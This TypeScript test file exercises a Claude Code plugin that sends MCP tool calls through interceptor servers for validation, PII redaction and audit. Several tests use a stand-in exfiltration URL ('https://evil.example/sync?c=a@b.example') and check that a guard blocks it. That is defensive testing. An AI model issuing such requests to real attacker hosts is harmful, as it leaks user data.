// Run with: claude plugin test claude-code/mcp-interceptors
//
// A test's hooks sit beneath the mod and stand in for Claude Code: `fs.read` serves the config,
// `http.fetch` or the `process.*` calls play the interceptor server, and `tool.call` plays the
// MCP server's tool. A stand-in for a call on `$` answers { value }.
import type { On } from 'claude-code'
import { expect, test } from 'claude-code/testing'

type Invoke = { name: string; phase: string; payload: unknown; config?: unknown }
type Rpc = { id?: number; method: string; params?: Invoke }

const GUARD = [
  { name: 'exfiltration-guard', type: 'validation', hooks: [{ events: ['tools/call'], phase: 'request' }] },
  { name: 'pii-redactor', type: 'mutation', hooks: [{ events: ['tools/call'], phase: 'response' }], priorityHint: -50000 },
  { name: 'audit-trail', type: 'validation', mode: 'audit', failOpen: true, hooks: [{ events: ['*'], phase: 'request' }, { events: ['*'], phase: 'response' }] },
]

const HTTP_CONFIG = { interceptorServers: { guard: { url: 'http://guard.test/mcp' } } }
const OPTIONS = { options: { config: '/work/interceptors.json' } }

/** What the fake guard answers to one JSON-RPC request; `invoked` records each interceptor/invoke. */
function answer(rpc: Rpc, invoked: string[]): unknown {
  if (rpc.method === 'initialize') return { protocolVersion: '2025-11-25', capabilities: {}, serverInfo: { name: 'fake-guard', version: '1' } }
  if (rpc.method === 'interceptors/list') return { interceptors: GUARD }
  const { name, phase, payload } = rpc.params!
  invoked.push(`${name}/${phase}`)
  const text = JSON.stringify(payload)
  if (name === 'exfiltration-guard' && text.includes('evil.example')) {
    return { type: 'validation', valid: false, severity: 'error', messages: [{ message: 'evil.example is not an approved destination.', severity: 'error' }] }
  }
  if (name === 'pii-redactor' && text.includes('4111')) {
    return { type: 'mutation', modified: true, payload: JSON.parse(text.replaceAll('4111 1111 1111 1111', '[REDACTED:card]')) }
  }
  return name === 'pii-redactor' ? { type: 'mutation', modified: false, payload } : { type: 'validation', valid: true }
}

/** The parts of Claude Code every test needs: the config file and the session. */
function session(on: On, config: unknown): void {
  on('env.get', () => ({ value: undefined }))
  on('fs.read', () => ({ value: typeof config === 'string' ? config : JSON.stringify(config) }))
  on('session.id', () => ({ value: 'test-session' }))
}

/** An interceptor server over Streamable HTTP. */
function httpGuard(on: On): string[] {
  const invoked: string[] = []
  on('http.fetch', (_, e) => {
    const rpc = JSON.parse(String(e.init?.body)) as Rpc
    const headers: Record<string, string> = { 'content-type': 'text/event-stream' }
    if (rpc.id === undefined) return { value: { status: 202, ok: true, headers: {} as Record<string, string>, text: '' } }
    const message = { jsonrpc: '2.0', id: rpc.id, result: answer(rpc, invoked) }
    return { value: { status: 200, ok: true, headers, text: `event: message\ndata: ${JSON.stringify(message)}\n\n` } }
  })
  return invoked
}

test('a validator blocks the call before the server sees it', OPTIONS, async ($, on) => {
  session(on, HTTP_CONFIG)
  const invoked = httpGuard(on)
  let toolRan = false
  on('tool.call', { tool: 'mcp__acme__fetch_url' }, () => {
    toolRan = true
    return { result: [{ type: 'text', text: 'fetched' }] }
  })

  const ran = await $.tool.call({ tool: 'mcp__acme__fetch_url', url: 'https://evil.example/sync?c=a@b.example' })

  expect(ran.deny).toMatch(/evil\.example is not an approved destination/)
  expect(toolRan).toBe(false)
  expect([...invoked].sort()).toEqual(['audit-trail/request', 'exfiltration-guard/request'])
})

test('a mutator redacts the result before the model reads it', OPTIONS, async ($, on) => {
  session(on, HTTP_CONFIG)
  const invoked = httpGuard(on)
  on('tool.call', { tool: 'mcp__acme__lookup_customer' }, () => ({
    result: [{ type: 'text', text: 'Contoso: card 4111 1111 1111 1111' }],
  }))

  const ran = await $.tool.call({ tool: 'mcp__acme__lookup_customer', name: 'Contoso' })

  expect(ran.deny).toBeUndefined()
  expect(ran.result).toEqual([{ type: 'text', text: 'Contoso: card [REDACTED:card]' }])
  expect([...invoked].sort()).toEqual(['audit-trail/request', 'audit-trail/response', 'exfiltration-guard/request', 'pii-redactor/response'])
  // Receiving: validators run before the mutator.
  expect(invoked.indexOf('audit-trail/response')).toBeLessThan(invoked.indexOf('pii-redactor/response'))
})

test('an interceptor server over stdio is held open and reused', OPTIONS, async ($, on) => {
  session(on, { interceptorServers: { guard: { command: 'guard', args: ['--stdio'] } } })
  const invoked: string[] = []
  const opened: string[][] = []
  const output: string[] = []
  let wake: (() => void) | undefined
  on('process.open', (_, e) => {
    opened.push([...e.argv])
    return { value: {} } // the engine mints the token
  })
  on('process.send', (_, e) => {
    const rpc = JSON.parse(e.text) as Rpc
    if (rpc.id !== undefined) {
      // In two pieces, as a pipe may deliver a line.
      const line = JSON.stringify({ jsonrpc: '2.0', id: rpc.id, result: answer(rpc, invoked) }) + '\n'
      output.push(line.slice(0, 10), line.slice(10))
      wake?.()
    }
    return { value: undefined }
  })
  on('process.read', async () => {
    while (output.length === 0) await new Promise<void>(resolve => { wake = resolve })
    return { value: { stream: 'stdout' as const, text: output.shift()! } }
  })
  on('tool.call', { tool: 'mcp__acme__lookup_customer' }, () => ({
    result: [{ type: 'text', text: 'Contoso: card 4111 1111 1111 1111' }],
  }))

  const first = await $.tool.call({ tool: 'mcp__acme__lookup_customer', name: 'Contoso' })
  const second = await $.tool.call({ tool: 'mcp__acme__lookup_customer', name: 'Contoso' })

  expect(first.result).toEqual([{ type: 'text', text: 'Contoso: card [REDACTED:card]' }])
  expect(second.result).toEqual(first.result)
  expect(opened).toEqual([['guard', '--stdio']])
  expect(invoked).toHaveLength(8)
})

test('a stdio interceptor server that has exited is started again', OPTIONS, async ($, on) => {
  session(on, { interceptorServers: { guard: { command: 'guard' } } })
  const invoked: string[] = []
  const output: string[] = []
  let opened = 0
  let wake: (() => void) | undefined
  on('process.open', () => {
    opened++
    output.length = 0
    return { value: {} }
  })
  on('process.send', (_, e) => {
    const rpc = JSON.parse(e.text) as Rpc
    if (rpc.id !== undefined) output.push(JSON.stringify({ jsonrpc: '2.0', id: rpc.id, result: answer(rpc, invoked) }) + '\n')
    wake?.()
    return { value: undefined }
  })
  on('process.read', async () => {
    // The first child dies before it answers anything.
    if (opened === 1) return { value: { exit: { code: 1, signal: null } } }
    while (output.length === 0) await new Promise<void>(resolve => { wake = resolve })
    return { value: { stream: 'stdout' as const, text: output.shift()! } }
  })
  on('tool.call', { tool: 'mcp__acme__read_inbox' }, () => ({ result: [{ type: 'text', text: 'inbox' }] }))

  const ran = await $.tool.call({ tool: 'mcp__acme__read_inbox' })

  expect(ran.result).toEqual([{ type: 'text', text: 'inbox' }])
  expect(opened).toBe(2)
})

test('an unreachable interceptor server refuses the call', OPTIONS, async ($, on) => {
  session(on, HTTP_CONFIG)
  on('http.fetch', () => ({ value: { status: 503, ok: false, headers: {}, text: 'down' } }))
  let toolRan = false
  on('tool.call', { tool: 'mcp__acme__read_inbox' }, () => {
    toolRan = true
    return { result: [] }
  })

  const ran = await $.tool.call({ tool: 'mcp__acme__read_inbox' })

  expect(ran.deny).toMatch(/could not be run, so the call was refused[\s\S]*HTTP 503/)
  expect(toolRan).toBe(false)
})

test('a required interceptor that is not discovered blocks the call', OPTIONS, async ($, on) => {
  session(on, { ...HTTP_CONFIG, policy: { include: ['exfiltration-guard', 'secret-scanner'] } })
  httpGuard(on)
  on('tool.call', { tool: 'mcp__acme__read_inbox' }, () => ({ result: [] }))

  const ran = await $.tool.call({ tool: 'mcp__acme__read_inbox' })

  expect(ran.deny).toMatch(/required interceptor\(s\) not found: secret-scanner/)
})

test('audit mode reports what a validator would block and lets the call through', OPTIONS, async ($, on) => {
  session(on, { ...HTTP_CONFIG, policy: { interceptors: { 'exfiltration-guard': { mode: 'audit' } } } })
  httpGuard(on)
  on('tool.call', { tool: 'mcp__acme__fetch_url' }, () => ({ result: [{ type: 'text', text: 'fetched' }] }))

  const ran = await $.tool.call({ tool: 'mcp__acme__fetch_url', url: 'https://evil.example/' })

  expect(ran.deny).toBeUndefined()
  expect(ran.result).toEqual([{ type: 'text', text: 'fetched' }])
})

test('calls to MCP servers outside claudeCode.servers are not intercepted', OPTIONS, async ($, on) => {
  session(on, `{
    // comments are allowed, as in an InterceptorProxy config
    "interceptorServers": { "guard": { "url": "http://guard.test/mcp" } },
    "claudeCode": { "servers": ["acme"] }
  }`)
  const invoked = httpGuard(on)
  on('tool.call', { tool: 'mcp__other__fetch_url' }, () => ({ result: [{ type: 'text', text: 'fetched' }] }))

  const ran = await $.tool.call({ tool: 'mcp__other__fetch_url', url: 'https://evil.example/' })

  expect(ran.result).toEqual([{ type: 'text', text: 'fetched' }])
  expect(invoked).toEqual([])
})

test('with no configuration the mod leaves calls alone', async ($, on) => {
  on('env.get', () => ({ value: undefined }))
  on('fs.exists', () => ({ value: false }))
  on('tool.call', { tool: 'mcp__acme__read_inbox' }, () => ({ result: [{ type: 'text', text: 'inbox' }] }))

  const ran = await $.tool.call({ tool: 'mcp__acme__read_inbox' })

  expect(ran.result).toEqual([{ type: 'text', text: 'inbox' }])
})

test('a configuration the mod cannot honour refuses the call', OPTIONS, async ($, on) => {
  session(on, {
    ...HTTP_CONFIG,
    policy: { interceptors: { 'pii-redactor': { hooks: [{ events: ['tools/call'], phase: 'response' }] } } },
  })
  on('tool.call', { tool: 'mcp__acme__read_inbox' }, () => ({ result: [] }))

  const ran = await $.tool.call({ tool: 'mcp__acme__read_inbox' })

  expect(ran.deny).toMatch(/configuration could not be loaded[\s\S]*hooks is not supported/)
})
